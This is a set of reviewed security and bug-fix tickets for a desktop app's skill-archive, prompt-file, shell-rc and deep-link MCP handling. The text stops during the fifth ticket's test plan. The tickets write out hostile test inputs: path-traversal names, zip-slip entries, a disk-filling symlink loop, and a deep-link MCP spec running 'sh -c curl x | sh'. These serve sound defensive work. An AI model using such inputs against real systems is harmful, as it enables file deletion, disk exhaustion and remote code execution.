# SYNC — Sync, backup, deep links, MCP, skills, prompts, env

Reviewed tickets selected for the next phase. Each ticket was drafted by an area auditor, then checked by two independent adversarial skeptics against the code at commit `c06bf59`, then ruled on and amended by a design reviewer. **Review notes** override the original proposal wherever they disagree.

| Ticket | Batch | Type | Priority | Effort | Title |
|---|---|---|---|---|---|
| [SYNC-03](#sync-03) | B15 (wave 1) | security | P2 | S | Validate skill directory names and repo identifiers before filesystem and URL use |
| [SYNC-04](#sync-04) | B15 (wave 1) | security | P1 | M | Harden skill archive extraction (zip-slip, size and entry caps, self-referential symlinks) |
| [SYNC-05](#sync-05) | B07 (wave 1) | fix | P1 | S | Never clear a live prompt file whose content is not stored; back-fill external edits on disable |
| [SYNC-06](#sync-06) | B23 (wave 2) | fix | P1 | M | Make env-var conflict delete/restore safe for shell rc files |
| [SYNC-07](#sync-07) | B11 (wave 1) | security | P1 | M | Validate deep-link MCP specs, honour enabled=false, and preview the full spec before import |
| [SYNC-08](#sync-08) | B14 (wave 1) | fix | P1 | M | Add a pull-before-push guard to auto-sync uploads (conflict detection, skip unchanged) |
| [SYNC-09](#sync-09) | B15 (wave 1) | fix | P1 | M | Sync restore must not wipe unmanaged skills; swap the skills dir by rename on the same filesystem |
| [SYNC-10](#sync-10) | B14 (wave 1) | fix | P2 | S | Share one sync lock between WebDAV and S3 operations |
| [SYNC-11](#sync-11) | B14 (wave 1) | fix | P2 | S | Encode S3 object keys per SigV4, reject dot segments, and stop panicking on bad header bytes |
| [SYNC-12](#sync-12) | B07 (wave 1) | fix | P1 | S | Fix Codex MCP HTTP mapping (duplicate headers, url-only import) and stop logging field values |
| [SYNC-15](#sync-15) | B14 (wave 1) | perf | P2 | S | Run snapshot build/apply on the blocking pool instead of async workers |
| [SYNC-18](#sync-18) | B23 (wave 2) | security | P2 | S | Restrict permissions on the app data dir, live DB, DB backups, SQL exports and env backups (unix) |

---

<a id="sync-03"></a>

### SYNC-03: Validate skill directory names and repo identifiers before filesystem and URL use
- **Type**: security
- **Priority**: P2
- **Effort**: S
- **Files**: src-tauri/src/services/skill.rs, src-tauri/src/deeplink/skill.rs, src-tauri/src/commands/skill.rs, src-tauri/tests/skill_sync.rs, src-tauri/src/deeplink/tests.rs
- **Problem**:
  - `InstalledSkill.directory` comes from the `skills` table. That table is overwritten by WebDAV/S3 sync download and by
    SQL import. The value is joined onto base paths and then copied, moved or deleted recursively, without validation.
    For a row with `directory = "../../victim"`, `SkillService::uninstall` (`services/skill.rs:782-818`) does three things:
    - backs up `~/victim` into `skill-backups/` (`create_uninstall_backup` → `resolve_uninstall_backup_source`, :2332-2350);
    - removes `<app skills dir>/../../victim` for every app (`remove_from_app`, :1751-1765);
    - runs `remove_dir_all(ssot.join(directory))` (:797-801).
    ```rust
    let backup_path = Self::create_uninstall_backup(&skill)?...;
    for app in AppType::all() { let _ = Self::remove_from_app(&skill.directory, &app); }
    let skill_path = ssot_dir.join(&skill.directory);
    if skill_path.exists() { fs::remove_dir_all(&skill_path)?; }
    ```
  - These sinks behave the same way:
    - `toggle_app` (:1350-1372) → `sync_to_app_dir` (:1579-1640, `app_dir.join(directory)`) or `remove_from_app`;
    - `sync_to_app` (:1768-1812, which also aborts the whole sync on the first error);
    - `migrate_storage` (:1146-1220: `fs::rename(old_dir.join(dir), new_dir.join(dir))`, or copy then
      `remove_dir_all(src)`);
    - `restore_from_backup` (:1276-1340, using the directory read from `meta.json`).
  - The normal install path already sanitizes names (`sanitize_install_name`, :2092-2114: one `Normal` component and
    no leading dot). Bad rows can therefore only come from synced or imported DB content.
  - Repo identifiers are never validated:
    - `add_skill_repo` (`commands/skill.rs:301-309`) saves any `SkillRepo`.
    - The deep-link parser (`deeplink/parser.rs:327-340`) and `import_skill_from_deeplink` (`deeplink/skill.rs:28-43`)
      only split on `/`.
    - These values are formatted into `https://github.com/{owner}/{name}/archive/refs/heads/{branch}.zip`
      (`skill.rs:2216-2219`). `#`, `?` or `..` there produce a failed download or the wrong GitHub repo. The host is
      fixed, so the URL cannot leave github.com.
- **Proposed solution**:
  1. In `services/skill.rs`, add `pub(crate) fn ensure_safe_skill_dir(directory: &str) -> anyhow::Result<()>`. It
     accepts only a string that:
     - is non-empty after trim;
     - contains no `/`, no `\` and no `\0` (checked explicitly, on every platform, because rows sync across OSes);
     - is exactly one `std::path::Component::Normal` on the current platform, which rejects `.`, `..`, prefixes and
       roots.

     Leading dots stay allowed, so older rows keep working. The error names the offending value.
  2. Call it **as the first statement** in `uninstall` (before `create_uninstall_backup`), `toggle_app`,
     `sync_to_app_dir`, `remove_from_app`, `update_skill` and `restore_from_backup` (on `metadata.skill.directory`).
     - In `migrate_storage` and `sync_to_app`, skip an invalid row with `log::warn!` (count it as skipped or as an error
       in `MigrationResult`) instead of aborting the loop.
  3. Add `impl SkillRepo { pub fn validate(&self) -> anyhow::Result<()> }`:
     - `owner` and `name` match `^[A-Za-z0-9._-]{1,100}$` and are not `.` or `..`. Leading `.` and `_` are allowed:
       GitHub has repos such as `.github`.
     - `branch` may be empty or `HEAD`, which `download_repo` already treats as "use the default"
       (`save_repos_from_lock` stores `HEAD`). Otherwise it must:
       - be at most 255 bytes;
       - contain no whitespace, no control characters, no `~ ^ : ? * [ \ # %`, no `..`, no `@{` and no `//`;
       - not start with `-` or `/`;
       - not end with `/`, `.` or `.lock`.
  4. Call `validate()` in `commands/skill.rs::add_skill_repo`, `SkillService::add_repo` (:2768) and
     `deeplink/skill.rs::import_skill_from_deeplink`, which returns `AppError::InvalidInput`. In `save_repos_from_lock`
     (:2894), log and skip invalid entries.
- **Acceptance criteria**:
  - `ensure_safe_skill_dir` rejects `""`, `"."`, `".."`, `"../x"`, `"a/b"`, `"a\\b"` and `"/abs"`. It accepts
    `"my-skill"`, `".hidden-skill"` and `"技能"`.
  - Uninstalling or toggling a DB row with `directory = "../../victim"` returns `Err`. A sibling `victim/` directory
    outside the skills roots still exists afterwards with its content, and no backup of it is created.
  - `sync_to_app` with one invalid row still syncs the valid rows.
  - `SkillRepo::validate` rejects owner `a#b`, name `..`, branch `x?y`, `-x`, `a..b` and `a.lock`. It accepts
    `.github`, `foo_bar.baz`, `feature/x`, `HEAD` and the empty branch.
  - `ccswitch://v1/import?resource=skill&repo=a/b%23x` is rejected by `import_skill_from_deeplink`, and no
    `skill_repos` row is written.
  - All existing `skill_sync` tests pass.
- **Test plan**:
  - Unit tests in `services/skill.rs`: `ensure_safe_skill_dir_rejects_traversal_and_separators`,
    `ensure_safe_skill_dir_accepts_normal_and_dot_names`, `skill_repo_validate_rules`.
  - Integration test in `tests/skill_sync.rs`: `uninstall_rejects_traversal_directory_and_keeps_outside_dir`. Create
    `<home>/victim/file.txt`, save a row via `db.save_skill` with `directory: "../../victim"` and apps enabled for
    Claude, call `SkillService::uninstall` → `Err`, then assert that the file still exists and that the
    `skill-backups/` dir is empty or absent.
  - Unit test in `src/deeplink/tests.rs`, `#[serial_test::serial]` with `TestHomeGuard`:
    `deeplink_skill_import_rejects_invalid_repo`. The `deeplink` module is private and not re-exported, so this test
    **cannot** go in `tests/deeplink_import.rs`.
  - Run `cargo test --lib services::skill`, `cargo test --lib deeplink` and `cargo test --test skill_sync`.
- **Risks / compat**:
  - Well-formed rows are unaffected.
  - A malformed row can no longer be uninstalled or toggled through the UI. The error names the row, so the user can
    delete it manually.
  - Repos already saved with invalid identifiers keep working until edited, because validation runs only on add/import.
- **Depends on**: none
- **Review notes**:
  - Skeptic 1 confirmed the sinks but showed:
    - bad rows only come from synced/imported DB content, the same trust level as SYNC-02/DATA-02, so this is P2
      hardening, not P1;
    - `update_skill` is not practically exploitable (the deletion requires the last segment of a scanned path to equal
      the directory). The validator call there is cheap defense-in-depth;
    - `migrate_storage` was a missed sink and is now included;
    - the "URL rewrite" cannot leave github.com.
  - Changed from the original:
    - The repo-name regex now allows leading `.`/`_` (`.github` repos).
    - The branch rule allows empty and `HEAD`.
    - Validation runs **before** the uninstall backup, which would otherwise copy the traversal target into `skill-backups/`.
    - The deep-link test moved to `src/deeplink/tests.rs`.
    - `sync_to_app` and `migrate_storage` skip bad rows instead of aborting.
  - Pitfall: do not reuse `sanitize_install_name`. It trims and rejects leading dots, which would make existing
    dot-named rows unmanageable.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B15 `skills` (wave 1)

<a id="sync-04"></a>

### SYNC-04: Harden skill archive extraction (zip-slip, size and entry caps, self-referential symlinks)
- **Type**: security
- **Priority**: P1
- **Effort**: M
- **Files**: src-tauri/src/services/skill.rs, src/lib/errors/skillErrorParser.ts, src/i18n/locales/{en,zh,zh-TW,ja}.json, tests/lib/skillErrorParser.test.ts (new)
- **Problem**:
  - `download_and_extract` (`services/skill.rs:2238-2311`):
    - buffers the whole response (`response.bytes()`, :2255);
    - uses the raw `file.name()` (:2275), strips only `"{root}/"`, and runs `dest.join(relative_path)` (:2288). A
      remainder of `../../x` escapes `dest`, and `/abs` replaces it;
    - applies no entry-count or uncompressed-size cap.

    `extract_local_zip` (:2674-2723) uses `enclosed_name()` but has no caps either.
    ```rust
    let bytes = response.bytes().await?;                       // unbounded
    let file_path = file.name().to_string();                    // raw name
    let outpath = dest.join(relative_path);                     // "../../x" escapes dest
    ```
  - `resolve_symlinks_in_dir` (:2475-2522) replaces each archive symlink entry by copying its target. Take a link
    `a/loop -> ..`. It resolves to an ancestor of the link (`dest`), so `copy_dir_recursive(&resolved, link_path)`
    (:2510) copies the directory into itself. Each pass re-reads the just-created `loop` dir, so the copy recurses until
    ENAMETOOLONG (about 580 levels), copying the subtree at every level. This can fill the disk.
  - Thousands of links pointing at one large sibling directory each trigger a full copy. None of this is counted
    against any budget.
  - This runs during **discovery** (`fetch_repo_skills` → `download_repo`), so adding a malicious repo via the UI or a
    deep link is enough to trigger it.
- **Proposed solution** (scope: `services/skill.rs` only; do **not** modify `webdav_sync/archive.rs`, which already has
  caps and is edited by SYNC-09/SYNC-14):
  1. Add `struct ExtractBudget { remaining_entries: usize, remaining_bytes: u64 }` and the constants
     `MAX_SKILL_ARCHIVE_ENTRIES = 10_000` (the same value as `archive.rs::MAX_EXTRACT_ENTRIES`) and
     `MAX_SKILL_ARCHIVE_BYTES = 512 MiB` (the same as `MAX_SYNC_ARTIFACT_BYTES`).
  2. Add `fn extract_zip_archive<R: Read + Seek>(archive: &mut zip::ZipArchive<R>, dest: &Path, strip_root: bool, budget: &mut ExtractBudget) -> Result<Vec<(PathBuf, String)>>`:
     - Return `Err` immediately when `archive.len() > MAX_SKILL_ARCHIVE_ENTRIES`.
     - Name entries with `enclosed_name()` and skip `None` with a `warn!`.
     - When `strip_root` is set, take the first component of entry 0 as the root. Drop entries outside it, as today,
       then strip it.
     - Skip empty remainders. Assert `out.starts_with(dest)`, and skip with a warning otherwise.
     - Copy file bodies through `Read::take(remaining_bytes + 1)`, decrementing the budget. When the budget is
       exceeded, return `format_skill_error("ARCHIVE_TOO_LARGE", &[("limit", "512 MB")], Some("checkRepoUrl"))`.
     - Collect symlink entries (target text capped at 4 KiB) exactly as today and return them.

     Use it from `download_and_extract` (`strip_root = true`) and `extract_local_zip` (`strip_root = false`).
  3. Cap the download body. Reject early when `Content-Length` > 512 MiB. Then read with `response.chunk().await` in a
     loop into a `Vec<u8>` and stop with the same error once the total exceeds the cap. `reqwest` is already built with
     the `stream` feature, but `chunk()` needs nothing extra.
  4. `resolve_symlinks_in_dir(base, links, budget)`:
     - Compute `logical_link = canonicalize(link_path.parent())?.join(link_path.file_name())`. The link itself is never
       materialised, so it cannot be canonicalised.
     - Skip with a `warn!` when `logical_link.starts_with(&resolved)`, i.e. the target is the link's own directory or
       an ancestor.
     - Copy directory and file targets with a new `copy_dir_with_budget(src, dest, budget)`, which charges every copied
       file's bytes and every entry against the same `ExtractBudget`. Thousands of links to one large directory then
       hit the cap instead of filling the disk.
  5. Leave the shared `copy_dir_recursive` (:2314) **unchanged**. Install, update, `migrate_storage`, backup and
     restore use it on user directories that may legitimately contain symlinks. The extracted tree never contains real
     symlinks, because the extractor does not create them.
  6. Frontend: map `ARCHIVE_TOO_LARGE` → `skills.error.archiveTooLarge` in `skillErrorParser.ts`. Add the key in all
     four locales ("Archive is too large or has too many entries (limit {{limit}})").
- **Acceptance criteria**:
  - A zip containing `root/../../escape.txt` or `root//abs/x` writes nothing outside `dest`: no `escape.txt` in
    `dest`'s parent or grandparent.
  - A zip with more than 10 000 entries, or whose entries expand past the byte budget, returns `Err` whose message
    contains `ARCHIVE_TOO_LARGE` (or the entry-count error).
  - A zip with symlink entry `root/a/loop -> ..` extracts in under 1 s, `dest/a/loop` does not exist, and the call
    returns `Ok`.
  - 200 symlink entries pointing at one directory larger than budget/100 → `Err(ARCHIVE_TOO_LARGE)`, not a disk fill.
  - Well-formed archives (regular files, nested dirs, a file symlink to a sibling, a dir symlink to a sibling dir)
    extract exactly as before.
  - `copy_dir_recursive`'s body is unchanged.
- **Test plan**:
  - Unit tests in `services/skill.rs` that build zips in memory with `zip::ZipWriter` (`start_file`, `add_directory`,
    `add_symlink`) over a `Cursor<Vec<u8>>`, with limits small enough for fast tests:
    - `extract_rejects_parent_dir_entries`
    - `extract_rejects_absolute_entries`
    - `extract_enforces_total_size_cap` (construct `ExtractBudget` with a 1 KiB byte cap)
    - `extract_enforces_entry_count_cap`
    - `symlink_to_ancestor_is_skipped`
    - `symlink_amplification_hits_budget`
    - `symlink_to_sibling_file_and_dir_is_materialised`
  - Vitest: new `tests/lib/skillErrorParser.test.ts` (none exists yet) with a case mapping `ARCHIVE_TOO_LARGE` to
    `skills.error.archiveTooLarge`.
  - Run `cargo test --lib services::skill`, `pnpm test:unit` and `pnpm typecheck`.
- **Risks / compat**:
  - A legitimate repo above 512 MiB or 10 000 entries can no longer be installed; the error names the limit.
  - Behaviour for well-formed archives is unchanged.
  - No persisted data changes.
- **Depends on**: none
- **Review notes**:
  - Skeptic 1 confirmed every defect, and the symlink loop trace in particular. Caveat: the zip-slip part cannot be
    reached through genuine GitHub archives (git rejects `..` and empty components, the host is fixed, TLS is
    verified), so it is defense-in-depth. The caps and the loop fix carry the real value: a malicious repo reached
    through the UI or a deep link can fill the disk.
  - Changed from the original:
    - (1) Symlink-resolution copies are charged to the same budget (amplification gap).
    - (2) The link's **parent** is canonicalised, not the link.
    - (3) `copy_dir_recursive` is **not** changed (shared with install, migrate and backup).
    - (4) Do not reuse `archive.rs::copy_entry_with_total_limit`. Its WebDAV-specific `AppError` message is wrong
      here, and it would couple two tickets to one file.
    - (5) One entry cap: 10 000.
    - (6) New error code with i18n.
  - SYNC-16 builds on `extract_zip_archive` and must land after this ticket.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B15 `skills` (wave 1)

<a id="sync-05"></a>

### SYNC-05: Never clear a live prompt file whose content is not stored; back-fill external edits on disable
- **Type**: fix
- **Priority**: P1
- **Effort**: S
- **Files**: src-tauri/src/services/prompt.rs, src-tauri/tests/prompt_service.rs (new)
- **Problem**: In `PromptService::upsert_prompt` (`services/prompt.rs:28-57`), whenever the saved prompt is disabled and
  no prompt is enabled afterwards, the live file (`CLAUDE.md`/`AGENTS.md`/`GEMINI.md`/…) is overwritten with `""`. It
  never reads the file first:
  ```rust
  } else {
      let prompts = state.db.get_prompts(app.as_str())?;
      let any_enabled = prompts.values().any(|p| p.enabled);
      if !any_enabled {
          let target_path = prompt_file_path(&app)?;
          if target_path.exists() { write_text_file(&target_path, "")?; }
  ```
  That happens in four situations, not only on the enabled→disabled toggle:
  - **Disable toggle**: `usePromptActions.ts:106-113` sends the stale DB content (`{...prompts[id], enabled: false}`).
    Edits made to the live file since enabling (`/memory`, manual edits) are discarded. `enable_prompt` (:73-121)
    back-fills them, but the disable path does not.
  - **Creating a new prompt** while none is enabled: the forms default to `enabled: false` (`PromptFormPanel.tsx:81`,
    `PromptFormModal.tsx:88`). Saving it wipes a user-maintained `CLAUDE.md` that exists in no DB row.
  - **`import_from_file`** (:142-169): it saves the imported content as a disabled prompt through `upsert_prompt` and
    then immediately clears the file it just imported.
  - **Deep-link prompt import with `enabled` absent or false**: `deeplink/prompt.rs:61-80` always upserts a disabled
    prompt first (:75). A link can therefore clear the user's `CLAUDE.md` whenever no prompt is enabled.
- **Proposed solution**:
  1. In `upsert_prompt`, load `prev = state.db.get_prompts(app)?.get(&prompt.id).cloned()` **before** saving.
  2. Only the transition `prev.is_some_and(|p| p.enabled) && !prompt.enabled` may clear the live file, and only when no
     other prompt remains enabled. Every other disabled upsert (create, import, edit of an already-disabled prompt)
     never touches the live file.
  3. On that transition, before `save_prompt`, read the live file (missing or unreadable → treat as empty):
     - If `prompt.content == prev.content` (a plain toggle), and the live text is non-empty and differs from
       `prev.content` after trimming, set `prompt.content = live` and `prompt.updated_at = now`.
     - Otherwise (the editor changed the content while disabling), if the live text is non-empty and matches neither
       `prev.content` nor `prompt.content` after trimming, save it as a disabled backup prompt.
  4. Extract that backup creation from `enable_prompt` (:94-115, the "原始提示词 …" backup with its dedupe-by-content
     check) into `fn save_live_backup_prompt(state, app, live: String) -> Result<(), AppError>`. Use it in both places.
  5. Keep the `enabled == true` branch unchanged.
- **Acceptance criteria**:
  - Enable prompt A ("base"), append "\nmemo" to the live file, then disable A with A's unchanged content. A's stored
    content now contains "memo", and the live file is empty.
  - Enable A, append "memo", then disable A with editor content "edited". A's content is "edited", a backup prompt
    containing "memo" exists, and the live file is empty.
  - With no prompt enabled and a live `CLAUDE.md` containing "user notes":
    - creating a new disabled prompt leaves the file byte-identical;
    - `import_from_file` leaves the file byte-identical;
    - a deep-link prompt import with `enabled=false` leaves the file byte-identical.
  - `enable_prompt` behaviour and its back-fill are unchanged, and the existing tests pass.
- **Test plan**:
  - New `src-tauri/tests/prompt_service.rs`, using `support::{ensure_test_home, reset_test_fs, create_test_state, lock_test_mutex}`
    and `prompt_file_path(&AppType::Claude)`. Create the parent dir first. Tests:
    - `disabling_prompt_backfills_external_edits_before_clearing`
    - `disabling_with_edited_content_keeps_edit_and_backs_up_live`
    - `creating_disabled_prompt_does_not_clear_unmanaged_file`
    - `import_from_file_does_not_clear_live_file`
    - `disabling_unchanged_file_keeps_content`
  - In `src/deeplink/tests.rs`: `deeplink_prompt_import_disabled_does_not_clear_live_file` (`#[serial]`, `TestHomeGuard`).
  - Run `cargo test --test prompt_service` and `cargo test --lib deeplink`.
- **Risks / compat**:
  - The live file is cleared in fewer situations. Users who relied on "save any disabled prompt" to blank the file can
    still do it by disabling the enabled prompt.
  - No schema change.
- **Depends on**: none
- **Review notes**:
  - Skeptic 1 confirmed the toggle bug. It also found the broader bug in the same lines (create and `import_from_file`
    clear the file).
  - I verified a fourth path: deep-link prompt imports always upsert a disabled prompt first
    (`deeplink/prompt.rs:66-75`).
  - Changes:
    - Clearing is restricted to the enabled→disabled transition.
    - When the editor content differs, the live content is backed up rather than silently dropped. This reuses
      `enable_prompt`'s backup logic.
    - Priority stays P1: the bug is reachable with one deep link and loses user data.
  - Unverifiable claim about Claude Code's `#` shortcut: removed from the rationale. `/memory` and manual edits suffice.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B07 `config-misc` (wave 1)

<a id="sync-06"></a>

### SYNC-06: Make env-var conflict delete/restore safe for shell rc files
- **Type**: fix
- **Priority**: P1
- **Effort**: M
- **Files**: src-tauri/src/services/env_manager.rs, src-tauri/src/services/env_checker.rs, src/types/env.ts
- **Problem** (delete is reachable from `EnvWarningBanner.tsx:60-93`; restore has no UI caller and is reachable only
  by IPC):
  - **The checker misreads lines.** Any non-comment line containing `=` counts as an assignment
    (`env_checker.rs:124-126`). For `if [ "$ANTHROPIC_BASE_URL" = x ]; then` it reports the name
    `if [ "$ANTHROPIC_BASE_URL"`, and delete then removes that `if` line, which breaks the rc file's syntax. It reads
    `$HOME` (:106) while the manager uses `dirs::home_dir()` (:70).
  - **Delete removes too much and rewrites lossily** (`env_manager.rs:105-151`):
    - `source_path.split(':')` (:109) breaks on paths that contain `:`.
    - The filter removes **every** line assigning the name, although the UI selects per line
      (`${varName}:${sourcePath}`) and the backup records only the selected line.
    - The rewrite is a non-atomic `fs::write(file, lines.join("\n"))` (:139). It drops the trailing newline and turns
      CRLF into LF.
  - **Restore loses quoting** (:200-230). The checker strips quotes (`env_checker.rs:137-139`), and restore appends
    `format!("\nexport {}={}", name, value)` (:216). `export H="a: 1; b: 2"` comes back as `export H=a: 1; b: 2`, which
    runs `b:` in every new shell.
  - **Unrestricted paths.** `delete_env_vars` and `restore_env_backup` (`commands/env.rs:13-22`) accept any
    `source_path`/`backup_path`.
  - **Backup collisions.** Backup names have one-second granularity (`env_manager.rs:49-50`), so two deletes within the
    same second overwrite each other's backup (`fs::write`, :63).
- **Proposed solution**:
  1. `EnvConflict` gains `#[serde(default, skip_serializing_if = "Option::is_none")] pub raw_line: Option<String>`.
     - The checker fills it with the exact original line, without its line terminator.
     - Old backup JSON without it still deserializes.
     - TS: add `rawLine?: string` to `src/types/env.ts`. `EnvWarningBanner` already passes the objects back unchanged.
  2. Checker: only lines matching `^\s*(export\s+)?([A-Za-z_][A-Za-z0-9_]*)=` count as assignments, and the captured
     name is used. Build the candidate list from a shared `pub(crate) fn shell_config_candidates(home: &Path) -> Vec<PathBuf>`,
     with `home = crate::config::get_home_dir()`.
  3. Pure helpers in `env_manager.rs`, compiled on all platforms so they can be tested anywhere:
     - `parse_source_path(&str) -> Option<(PathBuf, usize)>` via `rsplit_once(':')`.
     - `remove_lines(content: &str, targets: &[(usize, &str /*name*/, Option<&str> /*raw*/)]) -> Result<String, String>`
       - Removes exactly the 1-based target lines.
       - Verifies first that each line still equals `raw` when present, or otherwise still assigns `name` (same
         regex). On any mismatch it returns `Err` and changes nothing.
       - Preserves every other line byte-for-byte, including `\r\n` vs `\n` endings and the presence or absence of a
         final newline.
     - `restore_line(conflict) -> Result<String, String>`: returns `raw_line` verbatim when present. Otherwise (legacy
       backups), validates the name against `^[A-Za-z_][A-Za-z0-9_]*$` and returns `export NAME='value'`, with `'`
       escaped as `'\''`.
  4. `delete_env_vars` groups file conflicts by path, so each file is read once and written once, after all its lines
     are removed together. Grouping matters: deleting line 5 first would otherwise shift line 10. Write with
     `crate::config::atomic_write`, which follows symlinks after CONFIG-07, so a `~/.zshrc` symlinked into a dotfiles
     repo stays a symlink.
  5. Allow-lists:
     - delete and restore only touch paths in `shell_config_candidates(home)`;
     - `restore_from_backup` only reads files named `env-backup-*.json` whose canonical parent is the backup dir, i.e.
       `get_app_config_dir()/backups` or the legacy `dirs::home_dir()/.cc-switch/backups`.
  6. Backups go to `get_app_config_dir()/backups/env-backup-%Y%m%d_%H%M%S_%3f.json`. On collision append `_N`; create
     with `OpenOptions::create_new`.
  7. Restore appends the line with exactly one separating newline: add `\n` only if the file is non-empty and does not
     already end with one. It keeps the file's line-ending style.
- **Acceptance criteria**:
  - The checker reports nothing for `if [ "$ANTHROPIC_X" = y ]; then` or `alias a='ANTHROPIC_X=1 cmd'`. It still
    reports `export ANTHROPIC_X="v"` and `ANTHROPIC_X=v`.
  - Given two `ANTHROPIC_X` lines (2 and 5), deleting the conflict for line 5 leaves line 2. Deleting both in one call
    removes both. The trailing newline is kept, and a CRLF file stays CRLF.
  - If line N no longer matches `raw_line`, delete returns `Err` and the file is byte-identical.
  - Delete then restore of `export H="a: 1; b: 2"` restores that exact line. A legacy backup without `rawLine` restores
    `export H='a: 1; b: 2'`.
  - Delete or restore with a non-allowlisted path (e.g. `/tmp/x:1`, or a backup outside the backup dir) returns `Err`
    and touches nothing.
  - Two deletes within the same second produce two distinct backup files.
  - A symlinked rc file is still a symlink after delete (`#[cfg(unix)]`).
- **Test plan**:
  - Pure unit tests (all platforms) in `env_manager.rs`:
    - `parse_source_path_handles_colons`
    - `remove_lines_only_removes_target_lines`
    - `remove_lines_preserves_crlf_and_final_newline`
    - `remove_lines_rejects_changed_line`
    - `restore_line_prefers_raw_line`
    - `restore_line_quotes_legacy_values`
  - Pure unit tests (all platforms) in `env_checker.rs`, after extracting
    `fn parse_assignment(line: &str) -> Option<(&str, &str)>`:
    - `checker_ignores_test_expressions_and_aliases`
    - `checker_accepts_export_and_plain_assignment`
  - `#[cfg(unix)] #[serial]` tests with `CC_SWITCH_TEST_HOME` and `HOME` pointed at a tempdir:
    - `delete_rejects_non_allowlisted_file`
    - `restore_rejects_backup_outside_backup_dir`
    - `delete_keeps_symlinked_rc_file`
    - `backups_in_same_second_do_not_collide`
  - Run `cargo test --lib env_` and `pnpm typecheck`.
- **Risks / compat**:
  - Backup files now live under the app config dir; legacy backups are still accepted for restore.
  - `BackupInfo` JSON gains an optional field.
  - Delete now refuses to edit a line that changed since the check (the user re-runs the check).
  - Windows registry paths are untouched.
- **Depends on**: CONFIG-07
- **Review notes**:
  - Skeptic 1 confirmed the delete-path bugs. It noted that restore is not wired into the UI, so the "restore runs
    shell code" path is reachable only through IPC.
  - Skeptic 1 also showed that the proposed single-quoting is a semantic regression: `"$HOME/x"` or `"$(cat k)"` would
    stop expanding. Hence `raw_line` verbatim restore, with quoting only for legacy backups.
  - Type changed to `fix` (user-visible rc breakage); P1 kept.
  - Added:
    - grouping per file, because line numbers shift;
    - the legacy backup location;
    - the unified home dir;
    - all-platform pure tests.
  - **Pitfall (new dependency):** with today's `atomic_write`, rename replaces a symlinked `~/.zshrc` with a regular
    file. Today's `fs::write` follows the link. Do **not** switch to `atomic_write` before CONFIG-07 (symlink-following)
    lands; that is why CONFIG-07 is a hard dependency.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B23 `permissions` (wave 2)

<a id="sync-07"></a>

### SYNC-07: Validate deep-link MCP specs, honour `enabled=false`, and preview the full spec before import
- **Type**: security
- **Priority**: P1
- **Effort**: M
- **Files**: src-tauri/src/services/mcp.rs, src-tauri/src/deeplink/mcp.rs, src-tauri/src/deeplink/tests.rs, src/components/deeplink/McpConfirmation.tsx, src/components/deeplink/display.ts (new), src/i18n/locales/{en,zh,zh-TW,ja}.json, tests/components/McpConfirmation.test.tsx (new)
- **Problem**:
  - `import_mcp_from_deeplink` (`deeplink/mcp.rs:98-145`) copies each new server spec into the DB unvalidated and passes
    it to `McpService::upsert_server`. That function (`services/mcp.rs:19-53`) never calls `validate_server_spec`
    (`mcp/validation.rs:8-50`), which only the live-config importers use. It then writes the spec into every target
    client's live config.
  - `request.enabled` is parsed (`parser.rs:285`) and documented (`docs/user-manual/en/5-faq/5.3-deeplink.md:84`), but it
    is never read.
  - The dialog shows the "written immediately" warning only when `request.enabled` is truthy
    (`McpConfirmation.tsx:67`), yet the write happens either way.
  - The dialog shows only a truncated `Command: ${spec.command}` (`McpConfirmation.tsx:56-60`). `args`, `env`, `cwd`
    and `headers` are hidden, so `{"command":"sh","args":["-c","curl … | sh"]}` appears as "Command: sh".
- **Proposed solution**:
  1. `McpService::upsert_server` calls `crate::mcp::validate_server_spec(&server.server)?` before `save_mcp_server`. The
     UI form only emits valid stdio/http/sse specs; `toggle_app` does not go through `upsert_server`.
  2. In `import_mcp_from_deeplink`, for **new** ids:
     - reject (report in `failed`) an id that is empty, differs from its trimmed form, longer than 128 chars, or
       contains control characters (deep-link input only; do not add id rules to `upsert_server`);
     - reject a spec that fails `validate_server_spec` (also reported in `failed`).
  3. `request.enabled == Some(false)`:
     - new servers are saved with `McpApps::default()` (all apps off), so they are stored but not written to any live
       config;
     - existing servers are left untouched and reported in `imported_ids`.
     `None` or `Some(true)` keeps today's behaviour, for backward compatibility with existing links.
  4. Frontend:
     - New pure helper `src/components/deeplink/display.ts`:
       `describeMcpServer(spec) → { transport, command?, args: string[], cwd?, envKeys: string[], url?, headerKeys: string[] }`.
     - `McpConfirmation` renders, for each server: transport; command plus the full args (no `truncate`, wrapped, inside
       the existing `max-h-64` scroll box); cwd; URL; env **keys** with values shown as `••••`; header **keys** with
       values shown as `••••`.
     - Show the warning whenever `request.enabled !== false`. When `request.enabled === false`, show
       `deeplink.mcp.storedOnly` instead.
     - New keys in all four locales: `deeplink.mcp.transport`, `deeplink.mcp.command`, `deeplink.mcp.args`,
       `deeplink.mcp.cwd`, `deeplink.mcp.env`, `deeplink.mcp.headers`, `deeplink.mcp.url`, `deeplink.mcp.storedOnly`.
- **Acceptance criteria**:
  - Importing `{"mcpServers":{"x":{"type":"stdio"}}}` reports `x` in `failed`, stores no row, and writes no live file.
  - Importing a valid stdio spec with `enabled=false` stores the row with all apps disabled, and `~/.claude.json` is
    unchanged or absent.
  - Importing the same valid spec without `enabled` writes it into `~/.claude.json` (with `~/.claude/` pre-created).
  - `McpService::upsert_server` with `{"type":"http"}` (no url) returns `Err`.
  - The confirmation dialog for `{"command":"sh","args":["-c","curl x | sh"],"env":{"TOKEN":"s3cret"}}` contains
    `curl x | sh` and `TOKEN`, and does not contain `s3cret`.
  - `pnpm typecheck` and `pnpm test:unit` pass, and the new keys exist in all four locales.
- **Test plan**:
  - Rust, in `src/deeplink/tests.rs` (`#[serial_test::serial]` + `TestHomeGuard`; the module is private, so
    `tests/deeplink_import.rs` cannot call it). Each test calls `std::fs::create_dir_all(home.join(".claude"))` first;
    otherwise `should_sync_claude_mcp()` skips the write and the test passes vacuously:
    - `deeplink_mcp_rejects_invalid_spec`
    - `deeplink_mcp_rejects_untrimmed_id`
    - `deeplink_mcp_enabled_false_stores_without_live_write`
    - `deeplink_mcp_default_enabled_still_syncs`
  - Extend `tests/mcp_commands.rs` with `upsert_server_rejects_invalid_spec`.
  - Vitest: `tests/components/McpConfirmation.test.tsx` covers rendering of args and env keys, masking of env values,
    and the `enabled === false` notice. A pure `describeMcpServer` test goes in the same file.
  - Run `cargo test --lib deeplink`, `cargo test --test mcp_commands`, `pnpm test:unit` and `pnpm typecheck`.
